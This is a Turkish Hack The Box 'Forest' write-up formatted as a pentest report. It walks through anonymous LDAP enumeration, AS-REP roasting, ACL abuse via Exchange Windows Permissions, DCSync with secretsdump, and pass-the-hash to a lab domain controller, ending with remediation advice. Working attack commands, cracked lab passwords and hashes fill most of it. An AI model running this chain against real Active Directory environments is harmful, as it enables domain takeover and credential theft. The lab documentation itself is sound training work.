---
title: "Hack The Box — Forest Writeup (CRTP Formatlı Pentest Raporu)"
date: "2026-12-05"
tags: ["Active Directory", "Anonymous LDAP Bind", "AS-REP Roasting", "ACL Abuse", "DCSync", "Pass-the-Hash", "CRTP"]
excerpt: "Anonim LDAP bind ile yapılan kimlik doğrulamasız kullanıcı numaralandırmasının ardından Kerberos ön kimlik doğrulaması kapalı bir servis hesabına karşı AS-REP Roasting, BloodHound ile tespit edilen çok adımlı bir ACL/grup üyeliği zincirinin (Account Operators → Exchange Windows Permissions → WriteDacl) istismarı ve DCSync ile Domain Admin hash'inin ele geçirilmesi."
read: "16 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir; hatalı/yanlış yazılan komutlar ve tekrar denemeler rapora dahil edilmemiş, yalnızca doğru ve başarılı akış belgelenmiştir.

---

## 1. Executive Summary

Bu değerlendirmede `htb.local` Active Directory ortamına karşı **sıfır kimlik bilgisiyle** başlanmış ve **Domain Controller üzerinde Administrator yetkisi** elde edilerek test tamamlanmıştır.

Saldırı zinciri, LDAP servisinin **anonim bind**'e izin vermesi sayesinde kimlik doğrulaması yapılmadan **tüm domain kullanıcılarının numaralandırılmasıyla** başlamıştır. Elde edilen kullanıcı listesinden bir hesabın **Kerberos ön kimlik doğrulamasının devre dışı** olduğu tespit edilmiş ve **AS-REP Roasting** ile bu hesabın parolası offline kırılmıştır. Bu hesapla yapılan **BloodHound** analizinde, kullanıcının dolaylı grup üyelikleri üzerinden (built-in **Account Operators** grubu → **Exchange Windows Permissions** grubuna `GenericAll` → domain nesnesi üzerinde `WriteDacl`) **DCSync** hakkı elde edebileceği bir yol tespit edilmiş; bu zincir adım adım istismar edilerek domaindeki tüm hesapların parola hash'leri (Administrator dahil) çekilmiş ve **Pass-the-Hash** ile Domain Controller'da tam yönetici erişimi sağlanmıştır.

**Kritiklik:** Kritik — zincir, Exchange kurulumunun domain'e miras bıraktığı **aşırı yetkili yerleşik gruplar** (bu, "Exchange Windows Permissions ACL zafiyeti" olarak literatürde bilinir) ile birleşince, sıradan ön kimlik doğrulaması zayıf bir servis hesabından doğrudan Domain Admin'e taşımıştır.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `FOREST.htb.local` |
| IP | `10.129.143.12` |
| Domain | `htb.local` |
| İşletim Sistemi | Windows Server 2016 (Build 14393) |
| Rolü | Domain Controller + Exchange entegrasyonu |
| Başlangıç Erişimi | Yok (unauthenticated → anonymous LDAP) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[Anonymous LDAP Bind] → tüm domain kullanıcıları numaralandırıldı
      │
      ▼
[AS-REP Roasting — GetNPUsers] → svc-alfresco: pre-auth kapalı → hash alındı
      │ hashcat (rockyou.txt)
      ▼
[svc-alfresco:s3rvice] → Evil-WinRM ile ilk erişim → USER FLAG
      │ BloodHound ile ACL analizi
      ▼
[svc-alfresco ∈ Account Operators (built-in, dolaylı)]
      │ Account Operators → GenericAll → Exchange Windows Permissions
      ▼
[Yeni kullanıcı (Burak) oluşturulup Exchange Windows Permissions'a eklendi]
      │ Exchange Windows Permissions → WriteDacl → Domain (DC=htb,DC=local)
      ▼
[Burak'a DCSync hakkı verildi] (PowerView + impacket-dacledit ile doğrulandı)
      │
      ▼
[secretsdump — DCSync] → Administrator NTLM hash ele geçirildi
      │ Pass-the-Hash
      ▼
[evil-winrm / psexec — Administrator] → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.143.12 -oN nmap.txt
```

```text
PORT      STATE SERVICE      VERSION
53/tcp    open  domain       Simple DNS Plus
88/tcp    open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-12-05 18:45:46Z)
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp   open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: HTB)
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf       .NET Message Framing
47001/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49664/tcp open  msrpc        Microsoft Windows RPC
49665/tcp open  msrpc        Microsoft Windows RPC
49666/tcp open  msrpc        Microsoft Windows RPC
49667/tcp open  msrpc        Microsoft Windows RPC
49671/tcp open  msrpc        Microsoft Windows RPC
49676/tcp open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
49677/tcp open  msrpc        Microsoft Windows RPC
49681/tcp open  msrpc        Microsoft Windows RPC
49698/tcp open  msrpc        Microsoft Windows RPC
Service Info: Host: FOREST; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Klasik bir Domain Controller profili. SMB'ye öncelik verildi.

```bash
nxc smb 10.129.143.12 --generate-hosts-file hosts
echo "10.129.143.12 FOREST FOREST.htb.local htb.local" >> /etc/hosts
```

---

### 4.2 Bulgu #1 — Anonim LDAP Bind ile Kimlik Doğrulamasız Kullanıcı Numaralandırması (CWE-287: Improper Authentication)

`guest` hesabı devre dışı olduğundan SMB/LDAP üzerinden guest girişi başarısız oldu:

```bash
nxc smb 10.129.143.12 -u 'guest' -p ''
nxc ldap 10.129.143.12 -u 'guest' -p ''
```
```text
SMB         10.129.143.12   445    FOREST           [-] htb.local\guest: STATUS_ACCOUNT_DISABLED
LDAP        10.129.143.12   389    FOREST           [-] htb.local\guest: STATUS_ACCOUNT_DISABLED
```

Ancak LDAP servisinin **anonim bind**'e (kullanıcı adı/parola hiç girmeden) izin verip vermediğini test ettik:

```bash
ldapsearch -x -H ldap://10.129.143.12 -s base -b "" "(objectclass=*)" namingContexts
```
```text
dn:
namingContexts: DC=htb,DC=local
namingContexts: CN=Configuration,DC=htb,DC=local
namingContexts: CN=Schema,CN=Configuration,DC=htb,DC=local
namingContexts: DC=DomainDnsZones,DC=htb,DC=local
namingContexts: DC=ForestDnsZones,DC=htb,DC=local
```

**Etki:** Hiçbir kimlik doğrulaması olmadan temel dizin bilgisine erişebildik. Bunun üzerine tam kullanıcı listesini çektik:

```bash
ldapsearch -x -H ldap://10.129.143.12 -b "DC=htb,DC=local" "(objectClass=user)" sAMAccountName
```

```text
# Sebastien Caron, Exchange Administrators, Information Technology, Employees, htb.local
dn: CN=Sebastien Caron,OU=Exchange Administrators,OU=Information Technology,OU=Employees,DC=htb,DC=local
sAMAccountName: sebastien

# Lucinda Berger, IT Management, Information Technology, Employees, htb.local
sAMAccountName: lucinda

# Andy Hislip, Helpdesk, Information Technology, Employees, htb.local
sAMAccountName: andy

# Mark Brandt, Sysadmins, Information Technology, Employees, htb.local
sAMAccountName: mark

# Santi Rodriguez, Developers, Information Technology, Employees, htb.local
sAMAccountName: santi
```

Daha pratik bir yöntem olarak `nxc ldap` ile boş kimlik bilgisiyle (anonymous) tüm kullanıcıları, son parola değişim tarihi ve açıklama alanlarıyla birlikte toplu çektik:

```bash
nxc ldap 10.129.143.12 -u '' -p '' --users
```

```text
LDAP        10.129.143.12   389    FOREST           [*] Enumerated 31 domain users: htb.local
-Username-                    -Last PW Set-       -BadPW-  -Description-
Administrator                 2021-08-30 20:51:58 0        Built-in account for administering the computer/domain
Guest                         <never>             0        Built-in account for guest access to the computer/domain
DefaultAccount                <never>             0        A user account managed by the system.
krbtgt                        2019-09-18 06:53:23 0        Key Distribution Center Service Account
sebastien                     2019-09-19 20:29:59 0
lucinda                       2019-09-19 20:44:13 0
svc-alfresco                  2026-12-05 14:20:16 0
andy                          2019-09-22 18:44:16 0
mark                          2019-09-20 18:57:30 0
santi                         2019-09-20 19:02:55 0
```

Oluşturulan temiz kullanıcı listesi (`users.txt`):
```text
Administrator
Guest
DefaultAccount
krbtgt
sebastien
lucinda
svc-alfresco
andy
mark
santi
```

**Neden kritik:** Normalde bir domain kullanıcısı olmadan bu bilgiye erişilemez; burada LDAP'ın yanlış yapılandırılması, saldırganın **sıfır kimlik bilgisiyle** doğrudan bir sonraki adıma (AS-REP Roasting için hedef listesi) geçmesini sağladı. `svc-alfresco` ismi, bir Alfresco (ECM) servis entegrasyonuna işaret ediyor ve genellikle bu tip servis hesapları zayıf/varsayılan parolalarla yapılandırılır — bir sonraki bulguda bu doğrulandı.

---

### 4.3 Bulgu #2 — AS-REP Roasting (Kerberos Pre-Authentication Devre Dışı)

```bash
impacket-GetNPUsers htb.local/ -usersfile users.txt -format hashcat -outputfile asrep.txt -dc-ip 10.129.143.12 -no-pass
```

```text
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sebastien doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User lucinda doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$svc-alfresco@HTB.LOCAL:08dabe872dda4095fb7dee9e3bde9e99$d0081bc51e9a4dd8f43510f892455cd22579164a251b7b536e705b704e0ea580e753ac5900de02d8873926c7cd56d42662222ef31691fd0b8515f8a1f2291913156d0c7bc021d4b30d5ceaf7da277038c16dd99f3bae1d1c74575f6ddab3517911a9f82656d8b76f826adfb239293167f354726b81b552b77a5c33ce3e1a7ff2bf20e9373d8ac142eeaab63302ca92aec7693b543b43b1e5b61af9930f230c17a1409ef445a4dcac12ce77882c35f7d05c8ee72c497c695bd724afcc68a2c6bd35b2113170796931322fc4404c53c69f2de171c55914f82ae7fca3f461c9a81d3c5e51503ff6
[-] User andy doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User mark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User santi doesn't have UF_DONT_REQUIRE_PREAUTH set
```

**Etki:** Listedeki tüm kullanıcılar arasında yalnızca `svc-alfresco`'nun `UF_DONT_REQUIRE_PREAUTH` bayrağı set edilmiş — yani bu hesap için parola bilmeden şifrelenmiş bir AS-REP bileti talep edilebiliyor. Bu bilet, hesabın NT hash'iyle şifrelendiğinden offline kırılabilir.

```bash
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

```text
$krb5asrep$23$svc-alfresco@HTB.LOCAL:08dabe872dda4095fb7dee9e3bde9e99$d0081bc51e9a4dd8f43510f892455cd22579164a251b7b536e705b704e0ea580e753ac5900de02d8873926c7cd56d42662222ef31691fd0b8515f8a1f2291913156d0c7bc021d4b30d5ceaf7da277038c16dd99f3bae1d1c74575f6ddab3517911a9f82656d8b76f826adfb239293167f354726b81b552b77a5c33ce3e1a7ff2bf20e9373d8ac142eeaab63302ca92aec7693b543b43b1e5b61af9930f230c17a1409ef445a4dcac12ce77882c35f7d05c8ee72c497c695bd724afcc68a2c6bd35b2113170796931322fc4404c53c69f2de171c55914f82ae7fca3f461c9a81d3c5e51503ff6:s3rvice

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

Mod `18200` ile kırılan parola: **`s3rvice`** → `svc-alfresco:s3rvice`

---

### 4.4 İlk Erişim ve User Flag

```bash
evil-winrm -i 10.129.143.12 -u svc-alfresco -p s3rvice
```

```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> cd ..
*Evil-WinRM* PS C:\Users\svc-alfresco> cd Desktop
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> ls

    Directory: C:\Users\svc-alfresco\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/5/2026  10:43 AM             34 user.txt

*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> cat user.txt
1ef162c5c9cb0e0fede9318dec361a40
```

---

### 4.5 Bulgu #3 — BloodHound ile Çok Adımlı ACL Zincirinin Tespiti

```bash
bloodhound-python -u svc-alfresco -p 's3rvice' -d htb.local -ns 10.129.143.12 -c All
```

```text
INFO: Found 1 domains
INFO: Found 2 computers
INFO: Found 32 users
INFO: Found 76 groups
INFO: Found 2 gpos
INFO: Found 15 ous
INFO: Found 20 containers
INFO: Found 0 trusts
INFO: Done in 00M 43S
```

Üretilen JSON dosyaları BloodHound arayüzüne yüklenip analiz edildi. Tespit edilen saldırı yolu, **üç adımlı** bir ayrıcalık yükseltme zinciri ortaya koydu:

1. **`svc-alfresco`**, built-in **`Account Operators`** grubunun (dolaylı) bir üyesi — bu grup, domain içinde kullanıcı/grup nesneleri oluşturma ve mevcut güvenlik gruplarına üye ekleme yetkisine sahip yerleşik bir gruptur.
2. BloodHound grafiğinde **`Account Operators` → `GenericAll` → `Exchange Windows Permissions`** kenarı görüldü — yani Account Operators üyeleri, Exchange Windows Permissions grubunun üyeliğini **tam kontrol** (`GenericAll`) ile değiştirebiliyor.
3. **`Exchange Windows Permissions` → `WriteDacl` → `DC=htb,DC=local`** (domain kök nesnesi) — bu grubun üyeleri, **domainin kendi ACL'ini (DACL) değiştirme** yetkisine sahip. Bu, teorik olarak domain nesnesine istediğimiz herhangi bir hakkı (örneğin DCSync) kendimize ekleyebileceğimiz anlamına geliyor.

**Neden bu zincir kritik:** Microsoft Exchange, kurulumu sırasında `Exchange Windows Permissions` grubuna domain nesnesi üzerinde `WriteDacl` hakkı verir (Exchange'in kendi posta kutusu/izin yönetimi için). Bu, iyi bilinen ama sıkça göz ardı edilen bir **Exchange post-install ACL zafiyeti**dir ve Account Operators gibi yerleşik, "zararsız" görünen bir gruba üyelik üzerinden tetiklenebilir.

---

### 4.6 Bulgu #4 — ACL Zincirinin İstismarı: DCSync Hakkının Kazanılması

**Adım 1 - Kontrolümüzde yeni bir kullanıcı oluştur (Account Operators yetkisiyle):**
```powershell
net user Burak 'Burak123!' /add /domain
```
```text
The command completed successfully.
```

**Adım 2 - Bu kullanıcıyı `Exchange Windows Permissions` grubuna ekle:**
```powershell
net group "Exchange Windows Permissions" Burak /add /domain
```
```text
The command completed successfully.
```
```powershell
net group "Exchange Windows Permissions" /domain
```
```text
Group name     Exchange Windows Permissions
Members
-------------------------------------------------------------------------------
Burak
```

**Neden önce kullanıcı oluşturduk:** `svc-alfresco`'nun kendisini doğrudan `Exchange Windows Permissions`'a eklemesi de mümkündü, ancak CRTP/pentest pratiğinde iz sürülebilirliği ayırmak ve servis hesabını "temiz" bırakmak için ayrı bir kontrollü kullanıcı (`Burak`) oluşturmak tercih edildi.

**Adım 3 - PowerView ile domain nesnesine DCSync hakkı ekle:**
```powershell
upload /home/kali/PowerView.ps1
Import-Module .\PowerView.ps1
Add-DomainObjectAcl -TargetIdentity "DC=htb,DC=local" -PrincipalIdentity Burak -Rights DCSync
```

**Neden `-Rights DCSync`:** PowerView'in bu kısayolu, DCSync için gereken iki extended right'ı (`DS-Replication-Get-Changes` ve `DS-Replication-Get-Changes-All`) otomatik olarak `Burak` için domain nesnesinin ACL'ine ekliyor — elle GUID bulup ACE yazmaya gerek kalmıyor.

**Doğrulama/alternatif — aynı işlemi Linux tarafından `impacket-dacledit` ile de tekrarladık:**
```bash
impacket-dacledit -action write -rights DCSync -principal Burak -target-dn "DC=htb,DC=local" -dc-ip 10.129.143.12 'htb.local/Burak:Burak123!'
```
```text
[*] DACL backed up to dacledit-20261205-144320.bak
[*] DACL modified successfully!
```

**Neden iki araçla da denendi:** `impacket-dacledit`, PowerView'in Windows tarafında yaptığı işlemi Linux'tan, Windows'a hiç dokunmadan tekrarlayabiliyor; ayrıca mevcut DACL'i otomatik olarak `.bak` dosyasına yedekleyerek **geri alınabilir** bir değişiklik yapıyor — gerçek bir angajmanda bu, iz bırakmayı en aza indirme (cleanup) açısından tercih edilen yöntem.

---

### 4.7 DCSync Saldırısı — Domain Admin Hash'inin Ele Geçirilmesi

```bash
impacket-secretsdump htb.local/Burak:'Burak123!'@10.129.143.12 -just-dc-user Administrator
```

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
htb.local\Administrator:500:aad3b435b51404eeaad3b435b51404ee:32693b11e6aa90eb43d32c72a07ceea6:::
[*] Kerberos keys grabbed
htb.local\Administrator:aes256-cts-hmac-sha1-96:910e4c922b7516d4a27f05b5ae6a147578564284fff8461a02298ac9263bc913
htb.local\Administrator:aes128-cts-hmac-sha1-96:b5880b186249a067a5f6b814a23ed375
htb.local\Administrator:des-cbc-md5:c1e049c71f57343b
```

**Neden `-just-dc-user Administrator`:** DCSync teknik olarak domaindeki **her** hesabın hash'ini çekebilir; burada gürültüyü azaltmak ve sadece ihtiyacımız olan hedefi (Administrator) almak için tek kullanıcıya daraltıldı.

**Elde edilen kritik veri — Administrator NTLM hash:** `32693b11e6aa90eb43d32c72a07ceea6`

---

### 4.8 Pass-the-Hash ve Root Flag

```bash
evil-winrm -i 10.129.143.12 -u 'Administrator' -H '32693b11e6aa90eb43d32c72a07ceea6'
```

```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/5/2026  10:43 AM             34 root.txt

*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
15d44a11d2b9030b3929a9a510af1b93
```

**Alternatif erişim yöntemi — aynı hash ile `psexec`:**
```bash
impacket-psexec -hashes 'aad3b435b51404eeaad3b435b51404ee:32693b11e6aa90eb43d32c72a07ceea6' htb.local/Administrator@10.129.143.12
```
```text
[*] Requesting shares on 10.129.143.12.....
[*] Found writable share ADMIN$
[*] Uploading file FRSzHnvJ.exe
[*] Opening SVCManager on 10.129.143.12.....
[*] Creating service PuyX on 10.129.143.12.....
[*] Starting service PuyX.....
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```

**Neden iki yöntem de gösterildi:** `evil-winrm` WinRM (5985) üzerinden PowerShell tabanlı interaktif bir shell sağlarken, `psexec` SMB/ADMIN$ üzerinden bir servis oluşturup klasik `cmd.exe` shell'i veriyor — WinRM bir nedenle kapatılmış/engellenmiş olsaydı `psexec` hazır bir alternatif olarak devrede kalırdı.

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | Anonim LDAP bind | Kimlik doğrulaması olmadan tüm domain kullanıcılarının listelenmesi |
| 2 | AS-REP Roasting (pre-auth kapalı) | `svc-alfresco` parolasının offline kırılması (User Flag) |
| 3 | Account Operators → Exchange Windows Permissions (GenericAll) | Kontrollü bir kullanıcının ayrıcalıklı Exchange grubuna sokulması |
| 4 | Exchange Windows Permissions → Domain (WriteDacl) | Domain nesnesinin ACL'inin değiştirilip DCSync hakkı eklenmesi |
| 5 | DCSync | Administrator'ın NTLM hash'inin çekilmesi |
| 6 | Pass-the-Hash | Domain Controller'da tam yönetici kontrolü (Root Flag) |

**Genel Sonuç:** Zincirin başlangıcı (anonim LDAP) tek başına orta risk taşısa da, Exchange kurulumunun miras bıraktığı aşırı yetkili yerleşik gruplarla birleşince **Domain Admin**'e kadar kesintisiz ilerlemiştir.

---

## 6. Remediation / Mitigation Önerileri

1. **Anonim LDAP Bind'in Kapatılması:** `dsHeuristics` özniteliği üzerinden anonim LDAP sorgularına izin veren yapılandırma kaldırılmalı; LDAP yalnızca kimliği doğrulanmış bağlantılara açık olmalı.
2. **Kerberos Pre-Authentication:** Tüm servis hesaplarında `Do not require Kerberos preauthentication` ayarının kapalı olduğu düzenli denetlenmeli.
3. **Servis Hesabı Parola Politikası:** `svc-alfresco` gibi servis hesapları için uzun, rastgele, rockyou benzeri sözlüklerde bulunmayan parolalar zorunlu kılınmalı; mümkünse gMSA'ya geçilmeli.
4. **Exchange Windows Permissions Grubunun Denetimi:** Bu grubun domain kök nesnesi üzerindeki `WriteDacl` hakkı, Exchange'in gerçekten ihtiyaç duyduğu minimum kapsama indirilmeli; mümkünse [Microsoft'un önerdiği ACL sıkılaştırmaları](https://docs.microsoft.com) uygulanmalı.
5. **Account Operators Grubunun Kısıtlanması:** Bu yerleşik grup, modern ortamlarda genellikle gereksizdir; üyelik mümkün olan en az sayıda hesapla sınırlandırılmalı veya tamamen boşaltılmalı.
6. **ACL Denetimi:** BloodHound ile periyodik tarama yapılmalı; `GenericAll`/`WriteDacl` gibi tehlikeli kenarların yerleşik gruplardan ayrıcalıklı Exchange gruplarına uzandığı yollar özellikle izlenmeli.
7. **DCSync İzleme:** Domain Controller olmayan kaynaklardan gelen replikasyon (DRSUAPI) istekleri için SIEM alarmı (Microsoft Defender for Identity / Event ID 4662) kurulmalı.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `ldapsearch`, `impacket-GetNPUsers`, `hashcat`, `evil-winrm`, `bloodhound-python` + BloodHound GUI, `PowerView.ps1`, `impacket-dacledit`, `impacket-secretsdump`, `impacket-psexec`

### B. Flags

**User Flag:** `1ef162c5c9cb0e0fede9318dec361a40`
**Root Flag:** `15d44a11d2b9030b3929a9a510af1b93`
